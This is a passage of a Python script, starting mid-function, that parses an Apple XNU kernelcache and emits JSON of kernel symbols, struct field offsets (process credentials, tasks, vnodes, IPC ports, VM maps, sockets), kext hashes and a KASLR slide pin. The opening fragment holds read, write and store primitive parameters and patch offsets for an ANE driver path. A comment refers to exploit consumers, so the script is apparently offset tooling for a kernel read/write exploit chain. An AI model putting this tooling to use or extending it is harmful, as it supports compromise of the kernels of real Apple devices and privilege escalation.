                    "text_exec_vmaddr": te.vmaddr,
                    "text_exec_size": te.vmsize,
                    "do_program_create": do_fs,
                    "complete_program_create": comp[0],
                    "program_load": load_fs,
                },
                "store": {
                    "pc1": store_pc,
                    "pc2": store_pc + 4,
                    "offset": store_offset,
                },
                "regs": {
                    "value": f"x{vreg}",
                    "base1": f"x{b1reg}",
                    "base2": f"x{b2reg}",
                },
                "slots": slots,
                "read": {
                    "resource_offset": res_c,
                    "pointer_offset": ptr_c,
                    "final_offset": final_c,
                    "v_sub": ptr_c,
                    "delta20": 0x08,
                    "delta28": delta28,
                    "out_offset": 0x80,
                },
                "benign": {
                    "v64_low": 1,
                    "v64_high": 1,
                    "delta20": 0xB0,
                    "delta28": 8,
                },
                "write": {
                    "delta28": 0x18,
                    "delta20": 0,
                },
                "patch_offsets": ANE_TEMPLATE_PATCH_OFFSETS,
            }
    return None

def extract(blob: bytes, symbols: dict[str, int] | None = None, kext_meta: list[dict] | None = None) -> dict[str, Any]:
    k = Kernel(blob)
    symbols = symbols or {}
    notes: list[str] = []
    offsets: dict[str, dict[str, Any]] = {}

    def add_many(d: dict[str, Any]):
        for name, info in d.items():
            if isinstance(info, dict) and "value" in info:
                offsets[name] = info
            elif isinstance(info, int):
                offsets[name] = {"value": info, "probe": "probe"}

    # metadata
    sha = hashlib.sha256(blob).hexdigest()
    text = blob
    m = re.search(rb"Darwin Kernel Version ([0-9.]+): ([^;]+); root:xnu-([^/ ]+)", text)
    darwin_version = m.group(1).decode() if m else None
    xnu_version = m.group(3).decode() if m else None
    outer_text = next((s for s in k.outer if s.name == "__TEXT"), k.outer[0] if k.outer else None)
    k_text = k.kernel.segment("__TEXT")
    linkinfo = next((s for s in k.kernel.segments if s.name == "__LINKINFO"), None)
    image_size = (linkinfo.vmaddr - k_text.vmaddr) if linkinfo else None

    # symbols
    sym_out: dict[str, Any] = {}
    for name in ("pinsertchild", "imageboot_mount_image", "vm_map_protect", "vm_object_deallocate",
                 "vm_object_compressor_pager_create", "panic_get_thread_proc_task", "proc_pidpathinfo_internal",
                 "proc_ro_ref_task", "task_create_internal", "task_init", "mach_port_kobject_description_from_user",
                 "vnode_getname_printable", "vnode_rele_internal", "vnode_ref_ext", "cache_enter_locked",
                 "vm_map_init", "vm_map_enter_impl", "sbappendstream", "fgetattrlist",
                 "telemetry_backtrace_to_string", "mach_exception_ast", "kauth_cred_free",
                 "mach_memory_entry_describe", "vm_map_copyout_internal"):
        if name in symbols:
            sym_out[name] = symbols[name]

    add_many(probe_pinsertchild(k, symbols)[0])
    add_many(probe_rootvnode(k, symbols)[0])
    for fn, args in (
        (scan_thread_options, (k,)),
        (scan_mach_exc_info, (k,)),
        (scan_thread_mutex, (k,)),
        (scan_machine_load_context, (k,)),
        (scan_task_exc_guard, (k,)),
        (scan_ipc, (k,)),
        (scan_vm_map_protect, (k, symbols)),
        (scan_vm_object, (k, symbols)),
        (probe_thread_ro, (k, symbols)),
        (probe_proc_fields, (k, symbols)),
        (probe_task_fields, (k, symbols)),
        (probe_ipc_port, (k, symbols)),
        (probe_vnode_fields, (k, symbols)),
        (probe_namecache, (k, symbols)),
        (probe_thread_task_threads, (k,)),
        (probe_vm_map_entry_extra, (k, symbols)),
        (probe_socket_carrier, (k, symbols)),
        (probe_fd_chain, (k, symbols)),
        (probe_thread_machine_upcb, (k, symbols)),
        (probe_proc_name_cred, (k, symbols)),
        (probe_vm_map_header_named, (k, symbols)),
        (probe_type_encodings, (k,)),
        (probe_99_static, (k,)),
    ):
        try:
            d, nts = fn(*args)
            add_many(d)
            notes.extend(nts)
        except Exception as exc:  # fail-closed per probe, keep going
            notes.append(f"{fn.__name__} failed: {exc}")

    apply_layout_offsets(offsets, notes)

    # Convenience aliases used by Terminus/RemoteCall/socket-carrier consumers.
    alias_map = {
        "vm_map_entry_object_pointer": "vm_map_entry_object_or_delta",
        "vm_map_entry_alias_offset": "vm_map_entry_alias",
        "vm_object_size": "vm_object_vo_un1_vou_size",
        "vm_object_refcount": "vm_object_ref_count",
        "socket_rcv_queue": "socket_so_rcv",
        "socket_rcv_tail": "socket_sb_mbtail",
        "socket_rcv_flags": "socket_sb_flags",
        "socket_rcv_mb": "socket_sb_mb",
        "socket_rcv_lastrecord": "socket_sb_lastrecord",
        "socket_rcv_so": "socket_sb_so",
        "fd_ofiles": "filedesc_fd_ofiles",
        "fileglob_socket": "fileglob_fg_data",
    }
    for alias, src in alias_map.items():
        if alias not in offsets and src in offsets:
            info = dict(offsets[src])
            info["probe"] = f"alias:{src}"
            offsets[alias] = info

    # kext inventory from fileset entries
    kexts = []
    meta_by_id = {x.get("id"): x for x in (kext_meta or []) if isinstance(x, dict)}
    # Kext fileset __LINKEDIT segments point at the shared kernel __LINKEDIT at
    # the end of the cache; hash only the kext-owned segments (exclude __LINKEDIT).
    outer_linkedit_off = None
    for s in k.outer:
        if s.name == "__LINKEDIT":
            outer_linkedit_off = s.fileoff
    for name, img in k.images.items():
        if name == "com.apple.kernel":
            continue
        segs = [s for s in img.segments if s.filesize > 0 and s.name != "__LINKEDIT"]
        if outer_linkedit_off is not None:
            segs = [s for s in segs if s.fileoff < outer_linkedit_off]
        if not segs:
            continue
        segs.sort(key=lambda s: s.vmaddr)
        h = hashlib.sha256()
        total = 0
        for s in segs:
            data = blob[s.fileoff:s.fileoff + s.filesize]
            h.update(s.name.encode() + b"\0")
            h.update(struct.pack("<Q", s.vmaddr))
            h.update(data)
            total += len(data)
        lo = min(s.fileoff for s in segs)
        md = meta_by_id.get(name, {})
        kexts.append({
            "bundle_id": name,
            "version": md.get("version"),
            "short_version": md.get("short_version_string"),
            "vmaddr": img.vmaddr,
            "fileoff": lo,
            "size": total,
            "sha256": h.hexdigest(),
            "hash_method": "sha256(concat(name\\0 + vmaddr + segment bytes); excludes __LINKEDIT)",
            "is_ane": bool(re.search(r"ANE", name)),
        })
    kexts.sort(key=lambda x: x["bundle_id"])
    result = {
        "schema_version": 1,
        "kernel": {
            "sha256": sha,
            "size": len(blob),
            "uuid": uuid_of(blob, k.kernel.fileoff),
            "darwin_version": darwin_version,
            "xnu_version": xnu_version,
            "fileset_text_base": hex(outer_text.vmaddr) if outer_text else None,
            "kernel_text_base": hex(k_text.vmaddr),
            "image_size": hex(image_size) if image_size else None,
            "segments": [
                {"name": s.name, "vmaddr": hex(s.vmaddr), "vmsize": hex(s.vmsize), "fileoff": hex(s.fileoff), "filesize": hex(s.filesize)}
                for s in k.kernel.segments if s.filesize > 0
            ],
            "kext_count": len(kexts),
        },
        "anchor_symbols": {k2: hex(v) for k2, v in sym_out.items()},
        "offsets": offsets,
        "kexts": kexts,
        "notes": notes,
    }
    slide_pin = probe_slide_pin(k)
    if slide_pin:
        result["slide_pin"] = slide_pin
    return result


if __name__ == "__main__":
    import argparse, json
    ap = argparse.ArgumentParser()
    ap.add_argument("kernelcache")
    ap.add_argument("--symbols-json")
    ap.add_argument("--kexts-json")
    ap.add_argument("--out")
    args = ap.parse_args()
    blob = open(args.kernelcache, "rb").read()
    symbols = {}
    if args.symbols_json:
        raw = json.load(open(args.symbols_json))
        symbols = {name: int(addr) for addr, name in raw.items() if isinstance(addr, str) and addr.isdigit()}
        # keep first address for duplicate names
        dedup = {}
        for name, addr in symbols.items():
            dedup.setdefault(name, addr)
        symbols = dedup
    kmeta = json.load(open(args.kexts_json)) if args.kexts_json else []
    res = extract(blob, symbols, kmeta)
    out = json.dumps(res, indent=2)
    if args.out:
        open(args.out, "w").write(out + "\n")
    else:
        print(out)
